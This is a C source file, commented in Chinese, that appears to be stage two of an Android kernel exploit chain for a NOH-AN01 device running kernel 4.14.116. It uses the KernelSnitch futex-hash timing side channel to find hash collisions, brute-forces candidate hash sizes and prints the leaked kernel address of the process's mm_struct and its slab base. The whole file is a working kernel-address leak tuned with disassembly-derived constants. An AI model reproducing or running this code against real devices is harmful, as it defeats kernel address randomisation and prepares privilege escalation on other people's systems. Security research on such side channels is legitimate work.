/*
 * stage2_ks.c — NOH-AN01 4.14.116 KernelSnitch 侧信道验证（只读、无提权动作）
 *
 * 目标：验证 futex 哈希侧信道能否泄漏当前进程 mm_struct 的内核地址。
 * 依据：反汇编 hash_futex(0x20d7fc)/futex_init(0x28064f8) 确认
 *       futex_hashsize = roundup_pow_of_two(256 * num_possible_cpus) = 2048。
 * 参数：mm_struct 960B / order 3 (8 pages, 34 objs/slab, /proc/slabinfo 实测)
 *
 * 用法：/data/local/tmp/stage2_ks [collisions]
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <time.h>
/* 4.14.116 反汇编实证：__va() = (phys - memstart_addr) | 0xffffffc000000000。
 * 线性映射从 0xffffffc000000000 起（256GB 窗口）；先扫整个 255GB
 * （顶部 1GB 留给 vmemmap，避免 end 对齐回绕）。 */
#define KERNELSNITCH_IDENTITY_START 0xffffffc000000000ULL
#define KERNELSNITCH_IDENTITY_END   0xffffffffc0000000ULL
#include "ks/kernelsnitch.h"

static double now_s(void) {
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  return ts.tv_sec + ts.tv_nsec / 1e9;
}

int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);
  int collisions = argc > 1 ? atoi(argv[1]) : 8;
  if (collisions < 2) collisions = 8;
  int ncpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
  printf("[*] stage2_ks: cpus=%d mm_sz=960 order=3 collisions=%d hashsize=2048\n",
         ncpu, collisions);

  double t0 = now_s();
  struct kernelsnitch_shared_state *ks = kernelsnitch_setup(960, 3, ncpu,
                                                            collisions, 1, 0);
  printf("[*] setup done in %.2fs\n", now_s() - t0);
  t0 = now_s();
  kernelsnitch_find_collisions(ks);
  printf("[*] find_collisions done in %.2fs state=%d\n", now_s() - t0, ks->state);
  if (!kernelsnitch_found_collisions(ks)) {
    printf("[-] collision finding failed\n");
    return 1;
  }
  unsigned long sizes[] = {2048, 1024, 512, 256, 4096};
  size_t found_mm = (size_t)-1;
  unsigned long found_h = 0;
  for (unsigned si = 0; si < sizeof(sizes) / sizeof(sizes[0]); si++) {
    unsigned long h = sizes[si];
    futex_hashsize = h; /* futex_hash() masks with this global */
    ks->mm_struct = (size_t)-1;
    ks->found = 0;
    ks->state = KERNELSNITCH_COLLISIONS_FOUND;
    t0 = now_s();
    kernelsnitch_bruteforce(ks);
    printf("[*] bruteforce hashsize=%lu done in %.2fs -> mm=%016zx\n", h,
           now_s() - t0, ks->mm_struct);
    if (ks->state == KERNELSNITCH_MM_FOUND) {
      found_mm = ks->mm_struct;
      found_h = h;
      break;
    }
  }
  if (found_mm == (size_t)-1) {
    printf("[-] mm_struct not found for any candidate hashsize\n");
    return 2;
  }
  size_t base = found_mm & ~(size_t)(32768 - 1);
  printf("[+] mm_struct=%016zx base=%016zx obj_index=%zu hashsize=%lu\n",
         found_mm, base, (found_mm - base) / 960, found_h);
  kernelsnitch_cleanup(ks);
  return 0;
}
